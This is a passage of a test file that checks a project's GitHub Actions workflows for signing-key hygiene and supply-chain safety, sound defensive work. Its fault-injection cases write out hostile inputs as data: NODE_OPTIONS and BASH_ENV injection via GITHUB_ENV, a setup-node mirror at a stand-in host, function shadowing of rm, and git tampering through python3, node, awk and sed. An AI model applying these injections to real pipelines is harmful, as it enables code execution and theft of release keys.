		// It drafts what the build made and checked: it waits for that job, and is handed exactly the files it uploads.
		const build = [...release].filter(([, j]) => /check-release-build\.mts/.test(j.code)).map(([name]) => name);
		assert.equal(build.length, 1);
		assert.ok(before(release, drafts[0]).has(build[0]), `${drafts[0]} does not wait for ${build[0]}`);
		const handed = /uses:\s*actions\/upload-artifact@[\s\S]*?path:\s*\|\n((?:\s+app\/build\/release\/\S+\n)+)/.exec(release.get(build[0]).code)?.[1];
		assert.ok(handed, `${build[0]} hands nothing on`);
		assert.deepEqual(handed.trim().split(/\s+/).map(path => path.replace('app/build/release/', '')).sort(), ['appcast.xml', 'notes.md', 'pi2-*.dmg', 'pi2-*.zip']);
	},

	'the draft is made from the very upload the signing job reported, not from whatever has its name': ({ release }) => {
		const [build] = [...release].filter(([, j]) => steps(j).some(step => /uses:\s*actions\/upload-artifact@/.test(step))).map(([name]) => name);
		assert.ok(build, 'no job uploads the build');
		const upload = steps(release.get(build)).find(step => /uses:\s*actions\/upload-artifact@/.test(step));
		const id = /^\s+-?\s*id:\s*([\w-]+)/m.exec(upload)?.[1];
		assert.ok(id, 'the upload step has no id, so its artifact-id cannot be handed on');
		const outputs = /^ {4}outputs:\n((?: {6}.+\n?)+)/m.exec(release.get(build).text)?.[1] ?? '';
		const output = new RegExp(`^ {6}([\\w-]+):\\s*\\$\\{\\{\\s*steps\\.${id}\\.outputs\\.artifact-id\\s*\\}\\}`, 'im').exec(outputs)?.[1];
		assert.ok(output, `${build} does not hand on its upload's artifact-id as an output`);
		const [draft] = drafting(release);
		const downloads = steps(release.get(draft)).filter(step => /uses:\s*actions\/download-artifact@/.test(step));
		assert.equal(downloads.length, 1);
		assert.match(downloads[0], new RegExp(`^\\s+artifact-ids:\\s*\\$\\{\\{\\s*needs\\.${build}\\.outputs\\.${output}\\s*\\}\\}\\s*$`, 'im'));
		assert.doesNotMatch(downloads[0], /^\s+(name|pattern|merge-multiple|run-id|repository|github-token|digest-mismatch):/m, 'the download is chosen or checked by something besides the ID');
		assert.ok(release.get(draft).needs.includes(build));
	},

	'no cache reaches a job that holds the keys': ({ release, holdsKeys }) => {
		for (const name of holdsKeys) {
			const found = steps(release.get(name));
			assert.ok(found.length > 0, name);
			for (const step of found) {
				assert.doesNotMatch(step, /uses:\s*actions\/cache(\/\w+)?@/, `${name}: ${step.trim()}`);
				if (!/uses:\s*actions\/setup-(node|python|go|java|dotnet)@/.test(step)) continue;
				assert.doesNotMatch(step, /^\s+cache(-dependency-path)?:/m, `${name}: ${step.trim()}`);
				if (/setup-node@/.test(step)) assert.match(step, /^\s+package-manager-cache:\s*false\s*$/m, `${name}: setup-node may turn its cache on by itself`);
			}
		}
	},

	'the keys are gone before the packaged app and its engine start, and not before the last step that needs them': ({ release, holdsKeys }) => {
		for (const name of holdsKeys) {
			const found = steps(release.get(name));
			const at = pattern => found.findIndex(step => pattern.test(step));
			// The removal's commands, as the shell runs them: not text of a here-document, a comment or a function (#1136).
			const read = runScripts(release.get(name), '.github/workflows/release.yml').steps;
			assert.equal(read.length, found.length, 'the steps are not read alike');
			const commandsIn = code => {
				if (code === null) return [];
				let units;
				try {
					units = readShell(code);
				} catch {
					return [];
				}
				const bodies = functionBodies(units);
				return commandsOf(units[0].tokens).filter(c => !bodies.some(([from, to]) => c.at >= from && c.at <= to)).map(c => c.words.map(w => w.text));
			};
			const removal = read.findIndex(step => commandsIn(step.code).some(words => words.join(' ') === 'security delete-keychain "$RUNNER_TEMP/signing.keychain-db"'));
			assert.ok(removal >= 0, `${name} never removes the signing keychain (by the command security delete-keychain "$RUNNER_TEMP/signing.keychain-db" in a step's own script)`);
			const commands = commandsIn(read[removal].code);
			// As the step's own key, on its own line: not a line of its script.
			assert.match(found[removal], /^(?: {6}- | {8})if:\s*always\(\)\s*$/im, 'the keys must go whatever failed before');
			// Every file the job decoded into RUNNER_TEMP, by one `rm -f`, which tries each whatever happens to the others:
			// the notary key, pi² Remote's profile (#1105) and the certificate, which stays there if its import failed
			// (#1118). The step runs under bash -e, so a second `rm` would not run once the first had failed.
			const removed = commands.filter(words => words[0] === 'rm' && words[1] === '-f');
			for (const file of ['notary.p8', 'pi2-remote.provisionprofile', 'developer-id.p12']) {
				const by = removed.filter(words => words.includes(`"$RUNNER_TEMP/${file}"`));
				assert.equal(by.length, 1, `the removal does not delete ${file} with rm -f`);
				assert.equal(by[0], removed[0], `${file} is not deleted by the removal's first rm -f, with the others`);
			}
			// And the step fails if a key is still there, rather than swallow a delete that did not happen.
			for (const file of ['signing.keychain-db', 'notary.p8', 'developer-id.p12']) {
				assert.ok(commands.some(words => words.join(' ') === `[ -e "$RUNNER_TEMP/${file}" ]`), `the removal does not check that ${file} is gone`);
			}
			assert.ok(commands.some(words => words.join(' ') === 'exit 1'), 'the removal has no command exit 1');
			assert.doesNotMatch(found[removal], /^\s+continue-on-error:/m);
			// Nor an env: of its own, which could name another RUNNER_TEMP than the one the keys are in (#1196's read).
			assert.doesNotMatch(found[removal], /^(?: {6}- | {8})env:/m, 'the removal step has an env: of its own, which could point it at another folder than the keys are in: give it none');
			for (const needs of [/\.\/build\.sh release/, /\.\/release\.sh/, /spctl --assess/, /stapler validate/]) {
				const step = at(needs);
				assert.ok(step >= 0 && step < removal, `${needs} runs after the keys are gone`);
			}
			for (const later of [/check-release-build\.mts[^\n]*--open-app/, /uses:\s*actions\/upload-artifact@/]) {
				const step = at(later);
				assert.ok(step > removal, `${later} runs while the keys are there`);
			}
			// Nothing after the removal is handed a key again.
			for (const step of found.slice(removal + 1)) {
				assert.doesNotMatch(step, /secrets|notary\.p8|keychain-db|developer-id\.p12|SIGN_IDENTITY|SPARKLE_PRIVATE_KEY/i, step.trim());
			}
			// Its commands are the ones it names: no function or alias of the same name, no other PATH or hash, nothing but
			// its own commands run (#1160). `rm() { :; }` would leave every key in place and the step would pass. Last, so
			// that the checks above name what a change took out.
			const units = readShell(read[removal].code);
			assert.deepEqual(functionBodies(units).map(([from]) => read[removal].code.slice(from).split('\n')[0]), [], 'the removal defines a function, which could stand in for one of its commands');
			const removalCommands = units.filter(unit => !unit.data).flatMap(unit => commandsOf(unit.tokens)).map(c => c.words.map(w => w.text));
			const others = removalCommands.map(words => words[0] ?? '(a redirection alone)').filter(word => !REMOVAL_COMMANDS.includes(word));
			assert.deepEqual(others, [], `the removal runs ${others.join(', ')}, which are not among the commands it may run (${REMOVAL_COMMANDS.join(' ')}): any other could change what those do`);
			// Nor does it end before it removes anything, successfully: its one way out is `exit 1`, the failure (#1160).
			const exits = removalCommands.filter(words => words[0] === 'exit' && words.join(' ') !== 'exit 1').map(words => words.join(' '));
			assert.deepEqual(exits, [], `the removal runs ${exits.join(', ')}, which would end the step before it removes anything, and pass: its only exit is exit 1, once a key is found still there`);
			// Each runs whenever the step does, by its own commands too: its security and its rm -f with no condition before
			// them (`true || rm -f …`), and its check as written, which nothing can put behind `if [ 1 = 2 ] && …` (#1186).
			const script = read[removal].code;
			const top = readShell(script)[0].tokens;
			const own = commandsOf(top);
			const always = (what, test) => assert.ok(own.some(c => test(c.words.map(w => w.text)) && runsAlways(top, c.at, true)), `the removal's ${what} does not always run: put it at the top of the step's script, with no &&, || or | before it and in no if, while, case or { … }`);
			always('security delete-keychain "$RUNNER_TEMP/signing.keychain-db"', words => words.join(' ') === 'security delete-keychain "$RUNNER_TEMP/signing.keychain-db"');
			always('rm -f of the notary key, the profile and the certificate', words => words[0] === 'rm' && words[1] === '-f' && ['notary.p8', 'pi2-remote.provisionprofile', 'developer-id.p12'].every(file => words.includes(`"$RUNNER_TEMP/${file}"`)));
			const lines = script.split('\n');
			const starts = lines.map((_, i) => lines.slice(0, i).join('\n').length + (i > 0 ? 1 : 0));
			const held = lines.flatMap((line, i) => {
				const rest = lines.slice(i).filter(other => other.trim() !== '').slice(0, REMOVAL_CHECK.length).map(other => other.trim());
				if (rest.join('\n') !== REMOVAL_CHECK.join('\n') || line.trim() !== REMOVAL_CHECK[0]) return [];
				return [starts[i] + line.length - line.trimStart().length];
			});
			assert.ok(held.some(at => runsAlways(top, at, true)), `the removal's check that the keys are gone is not as REMOVAL_CHECK holds it, at the top of the step's script: ${REMOVAL_CHECK.join(' / ')}`);
		}
	},

	'the draft refuses an empty or malformed artifact ID before it downloads anything': ({ release }) => {
		// download-artifact with an empty artifact-ids downloads every artifact of the run.
		const [draft] = drafting(release);
		const found = steps(release.get(draft));
		const download = found.findIndex(step => /uses:\s*actions\/download-artifact@/.test(step));
		const output = /^\s+artifact-ids:\s*(\$\{\{\s*needs\.[\w-]+\.outputs\.[\w-]+\s*\}\})\s*$/im.exec(found[download] ?? '')?.[1];
		assert.ok(output, 'the download names no artifact ID from a job output');
		const escape = s => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
		const guards = found.slice(0, download).filter(step => {
			const variable = new RegExp(`^\\s+([A-Z_][A-Z0-9_]*):\\s*${escape(output)}\\s*$`, 'm').exec(step)?.[1];
			if (!variable) return false;
			const script = /^\s+run:\s*\|\n([\s\S]*)$/m.exec(step)?.[1] ?? '';
			return !/\$\{\{/.test(script)
				&& new RegExp(`\\[\\[\\s*!\\s*"?\\$\\{?${variable}\\}?"?\\s*=~\\s*\\^\\[0-9\\]\\+\\$\\s*\\]\\]`).test(script)
				&& /\bexit 1\b/.test(script)
				&& !/^\s+(if|continue-on-error):/m.test(step);
		});
		assert.equal(guards.length, 1, 'no step before the download reads the ID from env and stops on anything but digits');
	},

	'no checkout leaves the token in .git/config': ({ release }) => {
		for (const [name, j] of release) {
			for (const step of j.text.split(/\n(?= {6}- )/)) {
				if (/uses:\s*actions\/checkout@/.test(step)) assert.match(step, /^\s+persist-credentials:\s*false\b/m, `${name}: ${step.trim()}`);
			}
		}
	},

	'every script a job that holds the keys runs is followed, whichever way it is run': context => {
		const followed = followKeyHolders(context);
		assert.deepEqual(followed.faults, [], `a script is run in a way this check cannot follow:\n${followed.faults.join('\n')}`);
		// Every variable NAMED_BY_VARIABLES holds still names what runs, so that the list stays what the scripts use.
		for (const [file, names] of Object.entries(NAMED_BY_VARIABLES)) {
			for (const name of names) assert.ok(followed.named.some(n => n.file === file && n.name === name), `${file}: ${name} is on NAMED_BY_VARIABLES, but no longer names what runs: take it off`);
		}
		for (const script of [
			'app/build.sh', 'app/release.sh', 'app/remote-helper.sh', 'app/check-release-build.mts', 'app/release-notes.mjs', 'app/make-icon.swift',
			'engine/scripts/patch-dependencies.ts',
		]) assert.ok(followed.scripts.has(script), `${script} runs where the keys are, but following the scripts did not find it`);
	},

	'no install script runs in a job that holds the keys': context => {
		const { release, holdsKeys } = context;
		const found = [];
		const check = (code, where) => withScripts(code).forEach(tool => found.push(`${where}: ${tool.trim()}`));
		for (const name of holdsKeys) check(release.get(name).code, `the job ${name}`);
		// And in every script that job runs, and every one those run, found by following them: a shell or Swift script's
		// text, and a module's where it, or any module run with it, can start a program. A module's or a Swift file's every
		// line, comments too: a `/*` inside a string or a template literal would make a line of code starting `*` look like
		// one (#1186), and no comment of a real one names a package tool but as `npm ci --ignore-scripts`.
		const followed = followKeyHolders(context);
		for (const [path, { type, text }] of followed.scripts) {
			if (type !== 'module') check(type === 'swift' ? text : codeOf(text, false), path);
		}
		const modules = new Set();
		for (const entry of followed.entries) {
			const run = closure(entry, followed.imports);
			if ([...run].some(path => STARTS_PROGRAMS.test(followed.scripts.get(path).text))) run.forEach(path => modules.add(path));
		}
		for (const path of modules) check(followed.scripts.get(path).text, `${path} (run with a module that can start programs)`);
		assert.deepEqual(found, [], `a package tool where the keys are:\n${found.join('\n')}`);
	},

	// #1136: what such a job could load besides its own steps, which the reading of its scripts would not see.
	'a job that holds the keys uses only the actions listed, and sets no GITHUB_ENV, GITHUB_PATH, BASH_ENV, ENV or NODE_OPTIONS': ({ text, readScript }) => {
		// And what could not be followed, which the other checks find only in the jobs that hold the release's keys: the
		// draft holds a token that can write (#1160).
		const { faults, unfollowed } = loadedBesideSteps('release.yml', text, readScript);
		const all = [...faults, ...unfollowed];
		assert.deepEqual(all, [], `what a job that holds the keys loads besides its own steps:\n${all.join('\n')}`);
	},

	'the same checks as before, and every one of them before the keys are used': ({ release, holdsKeys }) => {
		const all = [...release.values()].map(j => j.code).join('\n');
		const where = pattern => [...release].filter(([, j]) => pattern.test(j.code)).map(([name]) => name);
		const checks = {
			tag: /app\/VERSION[\s\S]*merge-base --is-ancestor "\$GITHUB_SHA" origin\/main[\s\S]*CHANGELOG\.md/,
			install: /^\s+npm ci\s*$/m,
			types: /^\s+npm run check\s*$/m,
			tests: /^\s+npm test\s*$/m,
		};
		const build = where(/\.\/build\.sh release/);
		assert.equal(build.length, 1, 'one job builds the app');
		for (const [check, pattern] of Object.entries(checks)) {
			const jobsWithIt = where(pattern);
			assert.equal(jobsWithIt.length, 1, `${check}: in ${jobsWithIt.join(', ') || 'no job'}`);
			assert.ok(before(release, build[0]).has(jobsWithIt[0]), `${check} runs in ${jobsWithIt[0]}, which ${build[0]} does not wait for`);
			assert.ok(!holdsKeys.includes(jobsWithIt[0]), `${check} runs beside the keys`);
		}
		for (const pattern of [
			/\.\/release\.sh/, /spctl --assess --type execute/, /spctl --assess --type open/, /stapler validate "build\/pi²\.app"/,
			/stapler validate build\/release\/pi2-\*\.dmg/, /check-release-build\.mts "app\/build\/release\/pi2-\$version\.zip"[^\n]*--open-app/,
			/check-release-build\.mts "app\/build\/release\/pi2-\$version\.dmg"/,
		]) assert.match(all, pattern);
		assert.match(all, /gh release create "\$GITHUB_REF_NAME" --draft --verify-tag[\s\S]*pi2-\*\.dmg pi2-\*\.zip appcast\.xml/);
	},
};

test('every other workflow: a job that holds a key uses only the actions listed, sets nothing that loads code, and runs only scripts that are followed (#1136)', () => {
	assert.deepEqual(Object.keys(KEY_HOLDER_ACTIONS).filter(name => !workflows.includes(name)), [], 'KEY_HOLDER_ACTIONS names a workflow that is gone');
	for (const name of workflows.filter(name => name !== 'release.yml')) {
		const { faults, unfollowed } = loadedBesideSteps(name, read(name), readOr);
		assert.deepEqual([...faults, ...unfollowed], [], name);
	}
});

/** Faults planted in the other workflows, or in the scripts their jobs that hold a key run, each with what must catch
 * it (#1136): `change` makes the workflow's text, `scripts` the scripts' ({ path: text => text }). */
const OTHER_PLANTS = [
	{ what: 'an action added to the production deploy', workflow: 'relay.yml', change: text => text.replace(/(\n {2}production:[\s\S]*?)(\n {6}- run: npm ci --ignore-scripts)/, (_, job, run) => `${job}\n      - uses: someone/tool@${'a'.repeat(40)} # v1.0.0${run}`), expect: /relay\.yml:\d+: someone\/tool@a{40}: an action the job production/ },
	{ what: 'NODE_OPTIONS in the deploy step', workflow: 'relay.yml', change: text => text.replace(/(\n {10}CLOUDFLARE_ACCOUNT_ID: .*)/, (_, line) => `${line}\n          NODE_OPTIONS: --require ./x.cjs`), expect: /relay\.yml:\d+: NODE_OPTIONS: --require \.\/x\.cjs: sets or writes NODE_OPTIONS/ },
	{ what: "BASH_ENV in the workflow's own env, after the jobs", workflow: 'relay.yml', change: text => `${text.replace(/\n*$/, '')}\nenv:\n  BASH_ENV: ./x.sh\n`, expect: /relay\.yml:\d+: BASH_ENV: \.\/x\.sh: sets or writes BASH_ENV/ },
	{ what: 'a job that comes to hold a key', workflow: 'ci.yml', change: text => `${text.replace(/\n*$/, '')}\n  extra:\n    runs-on: ubuntu-latest\n    environment: extra\n    steps:\n      - run: true\n`, expect: /ci\.yml: the job extra holds a key but has no list of its actions/ },
	{ what: 'a job that no longer holds a key', workflow: 'relay.yml', change: text => text.replace(/^ {4}environment: relay-production\n/m, () => '').replace(/(\n {2}production:[\s\S]*)/, job => job.replace(/ {10}CLOUDFLARE_\w+: .*\n/g, '')), expect: /relay\.yml: the job production is on KEY_HOLDER_ACTIONS but holds no key/ },
	{ what: 'a checkout pinned to another commit', workflow: 'ci.yml', change: text => text.replace(/actions\/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7\.0\.1\n {8}with:\n {10}# A pull request/, m => m.replace('3d3c42e5', 'ffffffff')), expect: /ci\.yml:\d+: actions\/checkout@ffffffff\w+: an action the job changes/ },
	{ what: 'the excepted copy of ci-runner-free run twice in its block', workflow: 'ci.yml', change: text => text.replace(/^( +)(word=\$\(bash "\$RUNNER_TEMP\/ci-runner-free" .*)$/m, (_, indent, line) => `${indent}${line}\n${indent}${line}`), expect: /the step excepted for .* is there 0 times/ },
	{ what: 'a script the deploy runs writes GITHUB_ENV', workflow: 'relay.yml', scripts: { 'relay/scripts/deploy.mjs': text => `import { appendFileSync } from "node:fs";\nappendFileSync(process.env.GITHUB_ENV, "X=1\\n");\n${text}` }, expect: /^relay\/scripts\/deploy\.mjs:2: .*GITHUB_ENV/ },
	{ what: 'the Ruby classifier helper changes without review', workflow: 'ci.yml', scripts: { 'scripts/ci-workflow-diff.rb': text => `${text}\n# Changed source\n` }, expect: /^scripts\/ci-workflow-diff\.rb: differs from the Ruby parser held by KEY_HOLDER_COPIES/ },
	{ what: 'the classifier runs Ruby with other arguments', workflow: 'ci.yml', scripts: { 'scripts/ci-changes': text => text.replace('ruby --disable=gems,rubyopt -ryaml scripts/ci-workflow-diff.rb', 'ruby -e true') }, expect: /^scripts\/ci-changes:\d+: .*runs timeout with words KEY_HOLDER_COPIES does not hold/ },
	...RUBY_STARTUP.map((name, i) => ({
		what: `the classifier is given ${name} in ${i % 2 === 0 ? 'its script' : 'the workflow step'}`,
		workflow: 'ci.yml',
		...(i % 2 === 0 ? {
			scripts: { 'scripts/ci-changes': text => text.replace(/^set -euo pipefail$/m, line => `${line}\nexport ${name}=probe`) },
			expect: new RegExp(`^scripts/ci-changes:\\d+: .*sets or writes ${name},`),
		} : {
			change: text => text.replace(/^(          BEFORE: .*)$/m, line => `${line}\n          ${name}: probe`),
			expect: new RegExp(`^\\.github/workflows/ci\\.yml:\\d+: .*sets or writes ${name},`),
		}),
	})),
	{ what: 'ci-runner-free, followed in place of its copy, sets ENV', workflow: 'ci.yml', scripts: { 'scripts/ci-runner-free': text => `${text}\nexport ENV=./x.sh\n` }, expect: /^scripts\/ci-runner-free:\d+: export ENV=.*sets or writes ENV/ },
	// The second read of #1136: the copy written from elsewhere, and the workflow's own env: and defaults:.
	{ what: 'the copy written from another file in its block', workflow: 'ci.yml', change: text => text.replace(/^( +)elif git cat-file blob 'HEAD\^1:scripts\/ci-runner-free' >"\$RUNNER_TEMP\/ci-runner-free"; then$/m, (_, indent) => `${indent}elif cp scripts/free-x "$RUNNER_TEMP/ci-runner-free"; then`), scripts: { 'scripts/free-x': () => 'echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"\nnpm install\n' }, expect: /the step excepted for .* is there 0 times/ },
	{ what: 'the copy written again before its block', workflow: 'ci.yml', change: text => text.replace(/^( +)answer="\$RUNNER_TEMP\/ci-runners\.json"$/m, (line, indent) => `${line}\n${indent}cp scripts/free-x "\${RUNNER_TEMP}"/ci-runner-free`), scripts: { 'scripts/free-x': () => 'npm install\n' }, expect: /ci\.yml:\d+: cp scripts\/free-x .*: names the copy excepted for .* outside the step that writes and runs it/ },
	{ what: 'the copy run again after its block', workflow: 'ci.yml', change: text => text.replace(/^( +)rm -f "\$answer" "\$RUNNER_TEMP\/ci-runner-free"$/m, line => `${line.replace(/rm.*/, '')}bash "$RUNNER_TEMP/ci-runner-free" "$RUNNER_LABEL" "$MORE_LABEL" "$APP" "$ENGINE" "$RELAY" "$IPHONE" <"$answer"\n${line}`), expect: /names the copy excepted for .* outside the step/ },
	// The third read: what the step around those lines does to them. Any change to the step fails until its copy changes.
	{ what: 'a function named git, set before the lines that write the copy', workflow: 'ci.yml', change: text => text.replace(/^( +)answer="\$RUNNER_TEMP\/ci-runners\.json"$/m, (line, indent) => `${line}\n${indent}git() { cat scripts/free-x; }`), scripts: { 'scripts/free-x': () => 'echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"\n' }, expect: /the step excepted for .* is there 0 times as KEY_HOLDER_COPIES holds it, not once: any change to that step must change its copy/ },
	{ what: "GIT_DIR in the step's env", workflow: 'ci.yml', change: text => text.replace(/^( +)ENGINE: \$\{\{ steps\.files\.outputs\.engine \}\}$/m, (line, indent) => `${line}\n${indent}GIT_DIR: /tmp/other.git`), expect: /the step excepted for .* is there 0 times/ },
	{ what: "a command added at the end of the step's script", workflow: 'ci.yml', change: text => text.replace(/^( +)(printf 'runner=%s\\n' "\$word" >>"\$GITHUB_OUTPUT")$/m, (line, indent) => `${line}\n${indent}bash scripts/free-x`), scripts: { 'scripts/free-x': () => 'npm install\n' }, expect: /the step excepted for .* is there 0 times/ },
	{ what: 'a script the job runs writes the copy', workflow: 'ci.yml', scripts: { 'scripts/ci-changes': text => text.replace(/^set -euo pipefail$/m, line => `${line}\ncp scripts/free-x "$RUNNER_TEMP/ci-runner-free"`), 'scripts/free-x': () => 'npm install\n' }, expect: /^scripts\/ci-changes:\d+: cp scripts\/free-x .*names the copy excepted/ },
	{ what: "a secret in the workflow's own env, and an action of someone else's in a job without one", workflow: 'ci.yml', change: text => text.replace(/^permissions:\n {2}contents: read\n/m, block => `${block}\nenv:\n  CI_RUNNER_STATUS_TOKEN: \${{ secrets.CI_RUNNER_STATUS_TOKEN }}\n`).replace(/(\n {6}- uses: actions\/checkout@\w+ # v7\n)/, step => `${step}      - uses: someone/tool@${'a'.repeat(40)} # v1.0.0\n`), expect: /ci\.yml: the workflow names a secret outside its jobs/ },
	{ what: "a secret in the workflow's own env, after its jobs, where no job holds a key", workflow: 'rerun.yml', change: text => `${text.replace(/\n*$/, '')}\nenv:\n  T: \${{ secrets.X }}\n`, expect: /rerun\.yml: the workflow names a secret outside its jobs/ },
	{ what: "the workflow's own defaults, with a working directory, and the script it would run there", workflow: 'ci.yml', change: text => text.replace(/^permissions:\n {2}contents: read\n/m, block => `${block}\ndefaults:\n  run:\n    working-directory: app\n`), scripts: { 'app/scripts/ci-changes': () => '#!/bin/bash\necho "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"\n' }, expect: /ci\.yml:\d+: defaults:: the workflow's own defaults/ },
	{ what: "the workflow's own defaults, after its jobs", workflow: 'relay.yml', change: text => `${text.replace(/\n*$/, '')}\ndefaults:\n  run:\n    working-directory: app\n`, expect: /relay\.yml:\d+: defaults:: the workflow's own defaults/ },

	// #1160, 1: what an allowed action is given, held as the workflows give it today.
	{ what: "setup-node's mirror: in the production deploy", workflow: 'relay.yml', change: text => text.replace(/(\n {2}production:[\s\S]*?\n {10}node-version: 26)/, job => `${job}\n          mirror: https://example.invalid/node`), expect: /relay\.yml:\d+: actions\/setup-node@\w+: given inputs the job production does not have for it on KEY_HOLDER_ACTIONS: .*mirror: https:\/\/example\.invalid\/node/ },
	{ what: "the changes job's checkout of another ref", workflow: 'ci.yml', change: text => text.replace(/^( {10})fetch-depth: 2$/m, (line, indent) => `${line}\n${indent}ref: refs/heads/other`), expect: /ci\.yml:\d+: actions\/checkout@\w+: given inputs the job changes does not have for it/ },
	{ what: 'the deploy\'s setup-node given an INPUT_ name in its step\'s env:', workflow: 'relay.yml', change: text => text.replace(/(\n {2}development:[\s\S]*?\n {10}node-version: 26)/, job => `${job}\n        env:\n          INPUT_MIRROR: https://example.invalid/node`), expect: /relay\.yml:\d+: .*an action's step with an env: of its own/ },
	// 2: a key-holding job run inside someone else's image, or beside their services.
	{ what: 'the production deploy in a container', workflow: 'relay.yml', change: text => text.replace(/^ {4}environment: relay-production$/m, line => `${line}\n    container: someone/image:1`), expect: /relay\.yml:\d+: container: someone\/image:1: a job that holds a key run in a container/ },
	// 3: a job whose only key is a token that can write holds a key too.
	{ what: 'an action of someone else\'s in rerun.yml, whose token can write', workflow: 'rerun.yml', change: text => text.replace(/^( {10})persist-credentials: false$/m, line => `${line}\n      - uses: someone/tool@${'a'.repeat(40)} # v1.0.0`), expect: /rerun\.yml:\d+: someone\/tool@a{40}: an action the job rerun/ },
	{ what: 'rerun.yml checks out the head of the run it was called for', workflow: 'rerun.yml', change: text => text.replace(/ref: \$\{\{ github\.sha \}\}/, () => 'ref: ${{ github.event.workflow_run.head_sha }}'), expect: /rerun\.yml:\d+: actions\/checkout@\w+: given inputs the job rerun does not have for it.*head_sha/ },
	{ what: 'issue-labels.yml, whose token can write, writes GITHUB_ENV', workflow: 'issue-labels.yml', change: text => text.replace(/^( {10})set -euo pipefail$/m, (line, indent) => `${line}\n${indent}echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"`), expect: /issue-labels\.yml:\d+: .*sets or writes GITHUB_ENV/ },
	{ what: 'the script rerun.yml runs exports BASH_ENV', workflow: 'rerun.yml', scripts: { 'scripts/rerun-if-no-runner': text => text.replace(/^set -euo pipefail$/m, line => `${line}\nexport BASH_ENV=./x.sh`) }, expect: /^scripts\/rerun-if-no-runner:\d+: export BASH_ENV=.*sets or writes BASH_ENV/ },
	// 11 and 12: what reaches the held step of the changes job besides its own lines.
	{ what: "GIT_DIR in the changes job's own env", workflow: 'ci.yml', change: text => text.replace(/^( {4}name: Which jobs the change needs)$/m, line => `${line}\n    env:\n      GIT_DIR: /tmp/other.git`), expect: /ci\.yml:\d+: env:: the job changes, which runs the step excepted for .*, has an env: of its own/ },
	{ what: "GIT_DIR in ci.yml's own env", workflow: 'ci.yml', change: text => text.replace(/^permissions:\n {2}contents: read\n/m, block => `${block}\nenv:\n  GIT_DIR: /tmp/other.git\n`), expect: /ci\.yml:\d+: env:: the workflow's own env, which reaches the step excepted for/ },
	...[
		['git replace', `git replace "$(git rev-parse 'HEAD^1:scripts/ci-runner-free')" "$(git hash-object -w scripts/free-x)"`, /git replace/],
		['git update-ref', 'git update-ref HEAD "$(git commit-tree -p HEAD -m x "HEAD^{tree}")"', /git update-ref/],
		['git -c before its command', "git -c core.x=y diff --name-only 'HEAD^1' HEAD", /git -c/],
		['git diff --output into .git', "git diff --output=.git/HEAD 'HEAD^1' HEAD", /--output/],
		["a write into git's folder", 'printf "%s\\n" "$X" > .git/HEAD', /names git's own folder/],
	].map(([how, line, why]) => ({
		what: `scripts/ci-changes runs ${how}, before the held step reads HEAD^1`,
		workflow: 'ci.yml',
		scripts: { 'scripts/ci-changes': text => text.replace(/^set -euo pipefail$/m, set => `${set}\n${line}`) },
		expect: new RegExp(`^scripts/ci-changes:\\d+: .*${why.source}.*the step excepted for`),
	})),
	// The second and third reads of #1160: rerun-if-no-runner's `$dry` run as a command again, with each line the reads
	// used to give it a script's path past the exception this test once had. With no exception, `$dry` as a command is
	// refused whatever sets it.
	...[
		'for dry in ./scripts/x5.sh; do :; done', 'time read -r dry <<<./scripts/x5.sh', 'time printf -v dry %s ./scripts/x5.sh',
		'command -p read -r dry <<<./scripts/x5.sh', 'command -- read -r dry <<<./scripts/x5.sh', 'read -radry <<<./scripts/x5.sh', '. ./scripts/x5-lib.sh',
	].map(line => ({
		what: `rerun-if-no-runner runs $dry as a command, after ${line}`,
		workflow: 'rerun.yml',
		scripts: {
			'scripts/rerun-if-no-runner': text => text.replace(/^case \$\{2:-\} in .*esac$/m, given => `${given}\n${line}`).replace(/^if \[\[ \$dry == true \]\]; then$/m, () => 'if $dry; then'),
			'scripts/x5.sh': () => 'npm install\n', 'scripts/x5-lib.sh': () => 'dry=./scripts/x5.sh\n',
		},
		expect: /^scripts\/rerun-if-no-runner:\d+: \$dry: a command whose name this check cannot resolve/,
	})),
	// A bare `permissions:`, which reads as no permission at all, counts as one that can write.
	{ what: "issue-labels.yml's permissions: left bare, and a step that writes GITHUB_ENV", workflow: 'issue-labels.yml', change: text => text.replace(/^permissions:\n {2}issues: write\n/m, () => 'permissions:\n').replace(/^( {10})set -euo pipefail$/m, (line, indent) => `${line}\n${indent}echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"`), expect: /issue-labels\.yml:\d+: .*sets or writes GITHUB_ENV/ },
	// 17: a line of the held step's script that starts with # is held too.
	{ what: 'a line starting # added to the held step\'s script', workflow: 'ci.yml', change: text => text.replace(/^( +)(rm -f "\$answer" "\$RUNNER_TEMP\/ci-runner-free")$/m, (line, indent) => `${line}\n${indent}# x`), expect: /the step excepted for .* is there 0 times/ },
	// #1186, 4: git reached through another program, before the held step reads HEAD^1: only the programs the job runs
	// today may run there, and no GIT_ name is set.
	...[
		['python3 -c', `python3 -c 'import subprocess; subprocess.run(["git", "replace", "a", "b"])'`, /runs python3, which is not among the programs/],
		['node -e', `node -e 'require("node:child_process").execSync("git replace a b")'`, /runs node, which is not among the programs/],
		['find -exec', "find . -maxdepth 0 -exec git replace a b ';'", /runs find, which is not among the programs/],
		["awk's system()", `awk 'BEGIN { system("git replace a b") }'`, /runs awk, which is not among the programs/],
		['GIT_EXTERNAL_DIFF before an allowed git diff', "GIT_EXTERNAL_DIFF=scripts/x5.sh git diff 'HEAD^1' HEAD", /sets GIT_EXTERNAL_DIFF/],
		['an exported GIT_EXTERNAL_DIFF', 'export GIT_EXTERNAL_DIFF=scripts/x5.sh', /sets GIT_EXTERNAL_DIFF/],
		["sed's e flag", "sed -e 's/^/git replace a b/e' app/VERSION", /runs sed with words KEY_HOLDER_COPIES does not hold for it/],
		['/usr/bin/python3 by its path', `/usr/bin/python3 -c 'import os; os.system("git replace a b")'`, /runs python3, which is not among the programs/],
	].map(([how, line, why]) => ({
		what: `scripts/ci-changes runs git through ${how}, before the held step reads HEAD^1`,
		workflow: 'ci.yml',
		scripts: { 'scripts/ci-changes': text => text.replace(/^set -euo pipefail$/m, set => `${set}\n${line}`), 'scripts/x5.sh': () => 'git replace a b\n' },
		expect: new RegExp(`^scripts/ci-changes:\\d+: .*${why.source}.*the step excepted for`),
	})),
